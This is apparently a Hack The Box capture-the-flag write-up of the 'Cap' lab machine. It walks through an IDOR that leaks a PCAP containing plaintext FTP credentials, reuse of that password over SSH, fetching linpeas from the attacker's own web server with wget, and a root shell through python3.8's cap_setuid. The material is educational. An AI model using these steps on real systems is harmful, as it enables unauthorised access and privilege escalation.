# Cap

> 🌐 **Web version (formatted with diagrams):** [imagitech.online/writeups/hackthebox/cap](https://imagitech.online/writeups/hackthebox/cap)

[Machine link](https://app.hackthebox.com/machines/Cap)

> A Linux machine running an HTTP server whose "Security Snapshot" feature is vulnerable to IDOR and reveals sensitive information through the downloaded PCAP files.

---

## Machine Information

| | |
|---|---|
| **Name** | Cap |
| **Platform** | Hack The Box |
| **Difficulty** | Easy |
| **OS** | Linux (Ubuntu 20.04.2 LTS) |
| **Attack vector** | IDOR on `/data/<id>` plus `cap_setuid` on `/usr/bin/python3.8` |

---

## Task 1: How many TCP ports are open?

```bash
nmap -sC -sV 10.129.92.2
```

![Nmap scan showing three open ports](../../../screenshots/cap-nmap.png)

```text
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Gunicorn
|_http-title: Security Dashboard
```

**Answer:** `3` (FTP on 21, SSH on 22, HTTP on 80).

---

## Task 2: The path of a Security Snapshot

After running a "Security Snapshot", the browser is redirected to `/data/3`. The path has the format `/[something]/[id]`, where `[id]` is the scan number.

![Security Dashboard with the data scans in the sidebar](../../../screenshots/cap-dashboard.png)

**Answer:** `data`

The `/data/3` page shows packet statistics and a Download button for the capture:

![Statistics page for scan 3 at /data/3](../../../screenshots/cap-data-page.png)

---

## Task 3: Other users' scans

**Answer:** yes

Changing the id in the URL returns other users' scans. The only valid ids are between 0 and 3.

---

## Task 4: The PCAP with sensitive data

**Answer:** `0`

Changing the id to `0` and inspecting the downloaded capture reveals credentials:

```bash
tcpdump -r 0.pcap
```

![tcpdump of 0.pcap showing FTP traffic](../../../screenshots/cap-pcap-http.png)

The capture contains an FTP login, including the password in clear text:

![tcpdump output showing FTP USER nathan and the masked password](../../../screenshots/cap-ftp-password.png)

```text
FTP: 220 (vsFTPd 3.0.3)
FTP: USER nathan
FTP: 331 Please specify the password.
FTP: PASS Buck…RM3!
FTP: 230 Login successful.
```

---

## Task 5: Protocol carrying the sensitive data

**Answer:** `ftp`

The username and password are visible as plaintext FTP commands in the capture.

---

## Task 6: Password reuse

**Answer:** `ssh`

The FTP password also works for SSH. From the nmap scan, the three open TCP ports are 21 (FTP), 22 (SSH) and 80 (HTTP). Log in as `nathan` with the password recovered from the pcap:

![SSH login as nathan](../../../screenshots/cap-ssh-login.png)

---

## User Flag

```text
nathan@cap:~$ ls
user.txt
nathan@cap:~$ cat user.txt
6dc0…f7f6
```

---

## Task 8: Privilege escalation vector

Download [linpeas](https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh) on your machine and serve it:

```bash
curl -O https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh
ip addr
# tun0: inet 10.10.14.173/23
python3 -m http.server
# Serving HTTP on 0.0.0.0 port 8000 ...
```

Fetch it on the target and make it executable:

```bash
nathan@cap:~$ wget http://10.10.14.173:8000/linpeas.sh
nathan@cap:~$ chmod +x linpeas.sh
nathan@cap:~$ ./linpeas.sh
```

![Running linpeas.sh on the target](../../../screenshots/cap-linpeas.png)

Under "Files with capabilities" linpeas lists:

```text
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

**Answer:** `/usr/bin/python3.8`

---

## Root Flag

Use the `cap_setuid` capability to change the effective user ID to root and spawn a shell:

```text
nathan@cap:~$ python3
Python 3.8.5 (default, Jan 27 2021, 15:41:15)
[GCC 9.3.0] on linux
>>> import os
>>> os.setuid(0)
>>> os.system('whoami')
root
>>> os.system('sh')
# cd /root
# ls
root.txt  snap
# cat root.txt
6250…efb5
```

![You have solved Cap](../../../screenshots/cap-solved.png)
